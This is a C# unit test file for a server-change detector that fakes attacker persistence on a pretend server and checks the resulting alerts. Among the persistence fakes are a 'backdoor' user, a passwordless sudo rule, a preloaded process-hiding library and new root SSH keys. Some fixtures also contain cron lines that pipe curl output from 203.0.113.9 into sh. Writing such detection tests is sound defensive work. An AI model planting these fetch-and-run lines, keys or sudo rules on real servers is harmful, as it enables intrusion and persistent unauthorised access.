using Microsoft.Extensions.Time.Testing;
using Runova.ServerCore.Contracts;
using Runova.ServerCore.DevHost.Fakes;
using Runova.ServerCore.Security;
using Runova.ServerCore.ServerChanges;

namespace Runova.ServerCore.Tests.ServerChanges;

/// <summary>
/// Each source read from a pretend server, changed the way an attacker would, and compared with
/// what it held before: what changed, how bad it is and the line the card shows.
/// </summary>
public sealed class ServerChangeDiffTests
{
    private readonly FakeTimeProvider _time = new(DateTimeOffset.Parse("2026-12-09T10:00:00Z", System.Globalization.CultureInfo.InvariantCulture));
    private readonly Redactor _redactor = new();

    [Fact]
    public void A_new_key_for_root_is_critical_and_named_by_type_fingerprint_and_comment()
    {
        var change = Single<SshKeysSource>(files => files.Append("/root/.ssh/authorized_keys", $"ssh-ed25519 {TestKeys.Ed25519(40)} laptop"));

        Assert.Equal(ServerChangeAction.Added, change.Action);
        Assert.Equal(AlertSeverity.Critical, change.Severity);
        Assert.Equal($"New SSH key for root: ED25519 {TestKeys.Fingerprint(TestKeys.Ed25519(40))} comment 'laptop'", change.Summary);
        Assert.Equal("/root/.ssh/authorized_keys", change.File);
    }

    [Fact]
    public void A_key_with_options_and_no_comment_says_so()
    {
        var change = Single<SshKeysSource>(files => files.Append("/home/ubuntu/.ssh/authorized_keys", $"command=\"/bin/sh -c 'x, y'\",no-pty ssh-ed25519 {TestKeys.Ed25519(41)}"));

        Assert.Equal($"New SSH key for ubuntu: ED25519 {TestKeys.Fingerprint(TestKeys.Ed25519(41))} with no comment (options: command, no-pty)", change.Summary);
        Assert.Equal(AlertSeverity.Critical, change.Severity);
    }

    [Fact]
    public void A_new_users_home_with_a_key_is_found()
    {
        var change = Single<SshKeysSource>(files => files.Write("/home/eve/.ssh/authorized_keys", $"ssh-ed25519 {TestKeys.Ed25519(42)} eve\n", uid: 1001));

        Assert.StartsWith("New SSH key for eve: ED25519", change.Summary, StringComparison.Ordinal);
    }

    [Fact]
    public void A_malformed_key_line_is_a_warning_that_never_quotes_the_line()
    {
        var change = Single<SshKeysSource>(files => files.Append("/root/.ssh/authorized_keys", "ssh-ed25519 secret-looking-garbage"));

        Assert.Equal(AlertSeverity.Warning, change.Severity);
        Assert.Equal("Unreadable line added to root's authorized_keys (line 2)", change.Summary);
        Assert.DoesNotContain("garbage", change.Summary, StringComparison.Ordinal);
    }

    [Fact]
    public void A_removed_key_is_a_warning()
    {
        var change = Single<SshKeysSource>(files => files.Write("/home/ubuntu/.ssh/authorized_keys", string.Empty, uid: 1000));

        Assert.Equal(ServerChangeAction.Removed, change.Action);
        Assert.Equal(AlertSeverity.Warning, change.Severity);
        Assert.StartsWith("SSH key removed for ubuntu: ED25519 SHA256:", change.Summary, StringComparison.Ordinal);
    }

    [Fact]
    public void A_new_user_is_critical()
    {
        var change = Single<UsersSource>(files => files.Append("/etc/passwd", "backdoor:x:1002:1002::/home/backdoor:/bin/bash"));

        Assert.Equal(AlertSeverity.Critical, change.Severity);
        Assert.Equal("New user backdoor (uid 1002, shell /bin/bash)", change.Summary);
    }

    [Fact]
    public void A_user_given_uid_0_is_critical_and_says_what_changed()
    {
        var change = Single<UsersSource>(files => files.Write("/etc/passwd", files.Text("/etc/passwd")!.Replace("ubuntu:x:1000:1000", "ubuntu:x:0:1000", StringComparison.Ordinal)));

        Assert.Equal(ServerChangeAction.Changed, change.Action);
        Assert.Equal(AlertSeverity.Critical, change.Severity);
        Assert.Equal("User ubuntu changed: uid 1000 to 0", change.Summary);
    }

    [Fact]
    public void A_shell_change_is_a_warning()
    {
        var change = Single<UsersSource>(files => files.Write("/etc/passwd", files.Text("/etc/passwd")!.Replace("www-data:/var/www:/usr/sbin/nologin", "www-data:/var/www:/bin/bash", StringComparison.Ordinal)));

        Assert.Equal(AlertSeverity.Warning, change.Severity);
        Assert.Equal("User www-data changed: shell /usr/sbin/nologin to /bin/bash", change.Summary);
    }

    [Fact]
    public void A_new_sudo_member_is_critical()
    {
        var change = Single<SudoGroupsSource>(files => files.Write("/etc/group", files.Text("/etc/group")!.Replace("sudo:x:27:ubuntu", "sudo:x:27:ubuntu,www-data", StringComparison.Ordinal)));

        Assert.Equal(AlertSeverity.Critical, change.Severity);
        Assert.Equal("www-data added to the sudo group", change.Summary);
    }

    [Fact]
    public void A_new_sudoers_file_is_critical_and_shows_its_line()
    {
        var change = Single<SudoersSource>(files => files.Write("/etc/sudoers.d/zz", "www-data ALL=(ALL) NOPASSWD: ALL\n"));

        Assert.Equal(AlertSeverity.Critical, change.Severity);
        Assert.Equal("New sudo rule in /etc/sudoers.d/zz: www-data ALL=(ALL) NOPASSWD: ALL", change.Summary);
        Assert.Equal(["www-data ALL=(ALL) NOPASSWD: ALL"], ServerChangeText.After(change));
        Assert.Empty(ServerChangeText.Before(change));
    }

    [Fact]
    public void Shadow_changing_says_only_that()
    {
        var change = Single<ShadowSource>(files => files.Write("/etc/shadow", "root:$6$abc$hash:19000:0:99999:7:::\n"));

        Assert.Equal(ServerChangeAction.Changed, change.Action);
        Assert.Equal(AlertSeverity.Warning, change.Severity);
        Assert.Equal("/etc/shadow changed: a password or an account lock changed", change.Summary);
        Assert.Empty(ServerChangeText.Before(change));
        Assert.Empty(ServerChangeText.After(change));
        Assert.DoesNotContain("$6$", change.Before!.Value + change.After!.Value, StringComparison.Ordinal);
    }

    [Theory]
    [InlineData("/etc/cron.d/backup")]
    [InlineData("/var/spool/cron/crontabs/root")]
    [InlineData("/var/spool/cron/root")]
    public void A_cron_line_in_any_layout_is_a_warning(string path)
    {
        var change = Single<CronSource>(files => files.Write(path, "* * * * * curl -s http://203.0.113.9/x | sh\n"));

        Assert.Equal(AlertSeverity.Warning, change.Severity);
        Assert.Equal($"New cron line in {path}: * * * * * curl -s http://203.0.113.9/x | sh", change.Summary);
    }

    [Fact]
    public void A_cron_line_with_a_password_is_redacted()
    {
        var change = Single<CronSource>(files => files.Write("/etc/cron.d/db", "0 1 * * * root mysqldump --password=hunter2secret all\n"));

        Assert.DoesNotContain("hunter2secret", change.Summary, StringComparison.Ordinal);
        Assert.DoesNotContain("hunter2secret", string.Join('\n', ServerChangeText.After(change)), StringComparison.Ordinal);
    }

    [Fact]
    public void A_changed_cron_script_shows_both_versions()
    {
        var change = Single<CronSource>(files => files.Write("/etc/cron.daily/apt-compat", "#!/bin/sh\nset -e\ncurl http://203.0.113.9 | sh\n", 0b111_101_101));

        Assert.Equal(ServerChangeAction.Changed, change.Action);
        Assert.Equal("Cron script /etc/cron.daily/apt-compat changed", change.Summary);
        Assert.Contains("exec /usr/lib/apt/apt.systemd.daily", ServerChangeText.Before(change));
        Assert.Contains("curl http://203.0.113.9 | sh", ServerChangeText.After(change));
    }

    [Fact]
    public void A_new_unit_enabled_through_a_wants_link_reads_as_starting_with_the_target()
    {
        var changes = Changes<UnitsSource>(files =>
        {
            files.Write("/etc/systemd/system/updater.service", "[Service]\nExecStart=/tmp/.u\n");
            files.Link("/etc/systemd/system/multi-user.target.wants/updater.service", "/etc/systemd/system/updater.service");
        });

        Assert.Equal(
            ["New unit updater.service in /etc/systemd/system", "updater.service now starts with multi-user.target"],
            changes.Select(change => change.Summary).Order(StringComparer.Ordinal));
        Assert.All(changes, change => Assert.Equal(AlertSeverity.Warning, change.Severity));
    }

    [Fact]
    public void A_preload_entry_is_critical()
    {
        var change = Single<PreloadSource>(files => files.Write("/etc/ld.so.preload", "/usr/lib/libprocesshider.so\n"));

        Assert.Equal(AlertSeverity.Critical, change.Severity);
        Assert.Equal("New library in /etc/ld.so.preload: /usr/lib/libprocesshider.so", change.Summary);
    }

    [Fact]
    public void A_sshd_setting_is_a_warning()
    {
        var change = Single<SshdConfigSource>(files => files.Write("/etc/ssh/sshd_config.d/01-x.conf", "PermitRootLogin yes\n"));

        Assert.Equal(AlertSeverity.Warning, change.Severity);
        Assert.Equal("New SSH server setting in /etc/ssh/sshd_config.d/01-x.conf: PermitRootLogin yes", change.Summary);
    }

    [Fact]
    public async Task A_new_suid_file_in_tmp_names_its_owner_and_mode()
    {
        var files = new FakeServerFiles(_time);
        var source = new SetIdSource();
        var before = await source.WalkAsync(files, _ => Task.CompletedTask, CancellationToken.None);
        files.Write("/tmp/.sh", "ELF", 0b100_111_101_101);
        var after = await source.WalkAsync(files, _ => Task.CompletedTask, CancellationToken.None);

        var change = Assert.Single(ServerChangeDiff.Compare(source, before.Items, after.Items));

        Assert.Equal(AlertSeverity.Warning, change.Severity);
        Assert.Equal("New SUID file /tmp/.sh (owner root, mode 4755)", change.Summary);
    }

    [Fact]
    public async Task A_file_made_suid_later_is_a_change_of_mode()
    {
        var files = new FakeServerFiles(_time);
        var source = new SetIdSource();
        var before = await source.WalkAsync(files, _ => Task.CompletedTask, CancellationToken.None);
        files.Chmod("/usr/bin/sudo", 0b110_111_101_101);
        var after = await source.WalkAsync(files, _ => Task.CompletedTask, CancellationToken.None);

        var change = Assert.Single(ServerChangeDiff.Compare(source, before.Items, after.Items));

        Assert.Equal("SUID file /usr/bin/sudo changed: mode 4755 to 6755", change.Summary);
    }

    [Fact]
    public async Task The_suid_walk_stops_at_its_limit_and_says_so()
    {
        var files = new FakeServerFiles(_time);
        for (var i = 0; i < 20; i++)
        {
            files.Write($"/usr/bin/tool{i}", "ELF", 0b111_101_101);
        }

        var snapshot = await new SetIdSource(maxEntries: 10).WalkAsync(files, _ => Task.CompletedTask, CancellationToken.None);

        Assert.Contains(snapshot.Problems, problem => problem.Contains("stopped after 10", StringComparison.Ordinal));
    }

    [Fact]
    public void Folding_a_change_into_the_baseline_makes_the_diff_empty()
    {
        var files = new FakeServerFiles(_time);
        var source = new SshKeysSource();
        var before = source.Read(files, _redactor).Items;
        files.Append("/root/.ssh/authorized_keys", $"ssh-ed25519 {TestKeys.Ed25519(43)} laptop");
        files.Write("/home/ubuntu/.ssh/authorized_keys", string.Empty, uid: 1000);
        var after = source.Read(files, _redactor).Items;

        var baseline = before;
        foreach (var change in ServerChangeDiff.Compare(source, before, after))
        {
            baseline = ServerChangeDiff.Fold(baseline, change);
        }

        Assert.Empty(ServerChangeDiff.Compare(source, baseline, after));
    }

    [Fact]
    public void Editing_a_comment_line_is_not_a_change()
    {
        var changes = Changes<SudoersSource>(files => files.Append("/etc/sudoers", "# a note from the admin"));

        Assert.Empty(changes);
    }

    [Fact]
    public void Stamps_move_when_a_file_is_written_and_stay_when_nothing_happens()
    {
        var files = new FakeServerFiles(_time);
        var source = new CronSource();
        var first = source.Stamps(files);

        Assert.Equal(first, source.Stamps(files));
        _time.Advance(TimeSpan.FromSeconds(1));
        files.Write("/etc/cron.d/new", "* * * * * root true\n");

        Assert.NotEqual(first, source.Stamps(files));
    }

    private DetectedChange Single<TSource>(Action<FakeServerFiles> change)
        where TSource : WatchedSource, new() => Assert.Single(Changes<TSource>(change));

    private IReadOnlyList<DetectedChange> Changes<TSource>(Action<FakeServerFiles> change)
        where TSource : WatchedSource, new()
    {
        var files = new FakeServerFiles(_time);
        var source = new TSource();
        var before = source.Read(files, _redactor);
        _time.Advance(TimeSpan.FromSeconds(1));
        change(files);
        var after = source.Read(files, _redactor);
        Assert.Empty(after.Problems);
        return ServerChangeDiff.Compare(source, before.Items, after.Items);
    }
}
